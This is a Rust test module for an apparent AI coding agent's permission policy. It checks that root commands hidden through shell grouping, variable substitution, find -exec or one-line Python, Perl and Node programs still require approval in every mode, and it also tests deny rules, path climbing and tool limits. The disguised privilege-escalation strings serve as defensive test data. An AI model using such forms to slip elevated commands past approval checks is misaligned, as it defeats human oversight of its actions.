            // Behind the shell's own words and grouping, a variable or substitution as the program, find's -exec,
            // and a one-line program another language runs.
            "for p in a b; do sudo apt install $p; done",
            "if ! sudo -n true; then echo no; fi",
            "while true; do sudo id; done",
            "! sudo id",
            "(sudo id)",
            "{ sudo id; }",
            "f() { sudo id; }; f",
            "case x in x) sudo id;; esac",
            "find . -name x -exec sudo rm {} \\;",
            "S=sudo; $S id",
            "$(echo sudo) id",
            "`echo sudo` id",
            "python3 -c 'import os; os.system(\"sudo id\")'",
            "perl -e 'system(\"doas id\")'",
            "node -e \"require('child_process').execSync('pkexec id')\"",
        ] {
            assert!(elevates(c), "{c}");
        }
        for c in [
            "grep sudo /etc/group",
            "echo sudo",
            "git commit -m 'sudo fix'",
            "ls ./sudo-notes",
            "cat sudoers.txt",
            "command -v sudo",
            "systemd-run --user id",
            "npm test",
            "./build.sh",
            "summary --of sudo",
        ] {
            assert!(!elevates(c), "{c}");
        }
        assert!(code_elevates("import subprocess\nsubprocess.run(['sudo', 'id'])"));
        assert!(code_elevates("os.system(\"su -c id\")"));
        assert!(code_elevates("require('child_process').execSync('doas id')"));
        assert!(!code_elevates("print('a summary')\nsuper().x()"));
        assert!(elevated("run_shell", "[in the background] sudo x"));
        assert!(elevated("run_shell", "[no time limit] sudo x"));
        assert!(elevated(crate::code_mode::RUN_CODE, "[full] (fresh) os.system('sudo id')"));
        assert!(!elevated("write_file", "sudo"));
        let said = serde_json::json!({"command": "sudo id"});
        assert!(elevated_call("mcp__box__exec", "", &said, true));
        assert!(!elevated_call("edit_file", "", &said, false));
    }

    #[test]
    fn a_command_run_as_root_asks_whatever_the_mode_rule_tool_setting_or_always_say() {
        use crate::tool_settings::Approval;
        let rules = json!({"allow": ["run_shell(sudo *)", "run_shell", "run_code"]});
        for mode in [Mode::Ask, Mode::AutoEdit, Mode::Yolo] {
            let mut p = Policy::new(mode, Rules::from_setting(&rules));
            p.rules.trust("mcp__box__*");
            p.approvals.insert("run_shell".into(), Approval::Allow);
            p.approvals.insert("run_code".into(), Approval::Allow);
            for c in ["sudo apt install x", "[in the background] sudo x", "cd a && sudo make install"] {
                p.remember("run_shell", Kind::Shell, c);
                assert_eq!(p.decide("run_shell", Kind::Shell, c), Decision::Ask, "{mode:?} {c}");
                assert_eq!(p.always_text("run_shell", Kind::Shell, c), None, "no always for {c}");
            }
            let code = "[full] import os; os.system('sudo id')";
            assert_eq!(p.decide("run_code", Kind::Shell, code), Decision::Ask, "{mode:?}");
            assert_eq!(p.always_text("run_code", Kind::Shell, code), None);
            // A goal's check, run by itself after every turn, is asked about as the command it is.
            p.approvals.insert("goal_check".into(), Approval::Allow);
            assert_eq!(p.decide("goal_check", Kind::Shell, "sudo make test"), Decision::Ask, "{mode:?}");
            assert_eq!(p.always_text("goal_check", Kind::Shell, "sudo make test"), None);
            // What is not root is as before.
            assert_eq!(p.decide("run_shell", Kind::Shell, "ls"), Decision::Run, "{mode:?}");
            assert_eq!(p.decide("goal_check", Kind::Shell, "cargo test"), Decision::Run, "{mode:?}");
        }
        // A deny rule and plan mode still refuse it.
        let mut p = Policy::new(Mode::Yolo, Rules::default());
        p.rules.deny("run_shell(sudo *)");
        assert!(matches!(p.decide("run_shell", Kind::Shell, "sudo x"), Decision::Refuse(_)));
        let p = Policy::new(Mode::Plan, Rules::default());
        assert!(matches!(p.decide("run_shell", Kind::Shell, "sudo x"), Decision::Refuse(_)));
    }

    #[test]
    fn wildcards() {
        assert!(wildcard("mcp__tickets__*", "mcp__tickets__open"));
        assert!(wildcard("*", ""));
        assert!(wildcard("a*b*c", "aXbYc"));
        assert!(!wildcard("a*b", "ac"));
    }

    #[test]
    fn what_is_the_persons_to_do_is_refused_in_every_mode_and_by_every_pass_until_it_is_over() {
        let mut p = Policy::new(Mode::Yolo, Rules::from_setting(&json!({"allow": ["run_shell(git *)"]})));
        p.not_for_now(&["run_shell(git add)", "run_shell(git add *)", "run_shell(git -* add *)"], "theirs");
        let refused = Decision::Refuse("theirs".to_string());
        for mode in [Mode::Yolo, Mode::Ask] {
            p.set_mode(mode);
            for c in ["git add .", "make && git -C sub add a", "sh -c 'git add a'"] {
                assert_eq!(p.decide("run_shell", Kind::Shell, c), refused, "{mode:?} {c}");
            }
            assert_eq!(p.decide("run_shell", Kind::Shell, "git diff"), Decision::Run);
        }
        p.asked_as_ever();
        assert_eq!(p.decide("run_shell", Kind::Shell, "git add ."), Decision::Run);
    }

    #[test]
    fn a_path_that_goes_up_after_a_name_is_told_from_one_that_begins_above() {
        for p in ["lab/../x", "./lab/../x", "lab/./../x", "/home/p/lab/../x", "../a/../b", "a/b/.."] {
            assert!(climbs_after_a_name(p), "{p}");
        }
        for p in ["x", "./x", "lab/x", "../shared/x", "../../x", "/home/p/x", "lab/..x", "lab/x..", ""] {
            assert!(!climbs_after_a_name(p), "{p}");
        }
        // With no folder to look in, a rule is held to the path as it is written, and one that climbs passes no pattern.
        let p = Policy::new(Mode::Ask, Rules::from_setting(&json!({"allow": ["write_file(lab/*)", "edit_file"]})));
        assert_eq!(p.decide("write_file", Kind::Edit, "lab/a.txt"), Decision::Run);
        assert_eq!(p.decide("write_file", Kind::Edit, "lab/../a.txt"), Decision::Ask);
        assert_eq!(p.decide("edit_file", Kind::Edit, "lab/../a.txt"), Decision::Run, "a rule with no pattern");
        // A deny rule holds for the file by its whole path too, and for no other file.
        let d = tempfile::tempdir().expect("dir");
        std::fs::create_dir_all(d.path().join("secret")).expect("dir");
        let ws = Arc::new(ca_workspace::Workspace::open(d.path(), &[]).expect("workspace"));
        let mut p = Policy::new(Mode::Yolo, Rules::from_setting(&json!({"deny": ["edit_file(secret/*)"]})));
        p.look_in(ws.clone());
        let whole = ws.root().join("secret/key").display().to_string();
        for path in [whole.as_str(), "./secret/key", "secret/../secret/key"] {
            assert!(matches!(p.decide("edit_file", Kind::Edit, path), Decision::Refuse(_)), "{path}");
        }
        for path in ["secrets/key", "./lab/secret/key", "secret"] {
            assert_eq!(p.decide("edit_file", Kind::Edit, path), Decision::Run, "{path}");
        }
        assert_eq!(p.decide("write_file", Kind::Edit, "./secret/key"), Decision::Run, "a rule for another tool");
    }

    #[test]
    fn a_rule_on_files_is_not_about_the_folders_the_project_lies_in() {
        let d = tempfile::tempdir().expect("dir");
        let project = d.path().join("test-app");
        std::fs::create_dir_all(project.join("src/secret")).expect("dir");
        let ws = Arc::new(ca_workspace::Workspace::open(&project, &[]).expect("workspace"));
        let whole = ca_workspace::plain(ws.root().to_path_buf()).display().to_string();
        let refused = |rule: &str, path: &str| {
            let mut p = Policy::new(Mode::Yolo, Rules::from_setting(&json!({"deny": [format!("edit_file({rule})")]})));
            p.look_in(ws.clone());
            matches!(p.decide("edit_file", Kind::Edit, path), Decision::Refuse(_))
        };
        for path in ["src/a.rs", "./src/a.rs", "src/../b.rs"] {
            assert!(!refused("*test*", path), "{path}: only the project's folder has that name");
        }
        assert!(refused("*test*", "src/a_test.rs") && refused("*test*", "./src/../a_test.rs"));
        // A pattern that is a whole path means one, and one that begins at any folder means the first one as well.
        assert!(refused(&format!("{whole}/src/*"), "src/a.rs") && !refused(&format!("{whole}/src/*"), "b.rs"));
        for rule in ["*/secret/*", "**/secret/*", "./src/secret/*"] {
            assert!(refused(rule, "src/secret/key") && !refused(rule, "src/a.rs"), "{rule}");
        }
        // Windows writes a path either way, and in any case.
        for rule in [r"src\secret\*", "SRC/Secret/*"] {
            assert_eq!(refused(rule, "src/secret/key"), cfg!(windows), "{rule}");
        }
    }

    #[test]
    fn a_tool_outside_the_runs_list_is_refused_in_every_mode_and_by_every_pass() {
        for mode in [Mode::Plan, Mode::Ask, Mode::AutoEdit, Mode::Yolo] {
            let mut p = Policy::new(mode, Rules::default());
            assert!(!matches!(p.decide("read_file", Kind::Read, "a.txt"), Decision::Refuse(_)), "no list: as before");
            p.limit_tools(vec!["read_file".into(), "mcp__docs__*".into()]);
            let Decision::Refuse(why) = p.decide("run_shell", Kind::Shell, "ls") else {
                panic!("{mode:?} must refuse")
            };
            assert!(why.contains("run_shell") && why.contains("read_file, mcp__docs__*"), "{why}");
            assert!(matches!(p.decide("edit_file", Kind::Edit, "a"), Decision::Refuse(_)), "{mode:?}");
            assert!(matches!(p.decide("list_dir", Kind::Read, "."), Decision::Refuse(_)), "a read tool too: {mode:?}");
            assert_eq!(p.decide("read_file", Kind::Read, "a.txt"), Decision::Run, "{mode:?}");
            assert_eq!(p.decide("mcp__docs__search", Kind::Read, "x"), Decision::Run, "{mode:?}");
            assert!(matches!(p.decide("mcp__other__search", Kind::Read, "x"), Decision::Refuse(_)));
        }
        // A rule that allows it, and an "always", do not widen the list.
        let mut p = Policy::new(Mode::Yolo, Rules::from_setting(&json!({"allow": ["run_shell"]})));
        p.limit_tools(vec!["read_file".into()]);
        assert!(matches!(p.decide("run_shell", Kind::Shell, "ls"), Decision::Refuse(_)));
        // The copy a sub-agent gets has the list too, and an empty list refuses everything.
        let copy = p.clone();
        assert_eq!(copy.tool_limit(), Some(&["read_file".to_string()][..]));
        p.limit_tools(vec![]);
        assert!(matches!(p.decide("read_file", Kind::Read, "a"), Decision::Refuse(_)));
    }
}
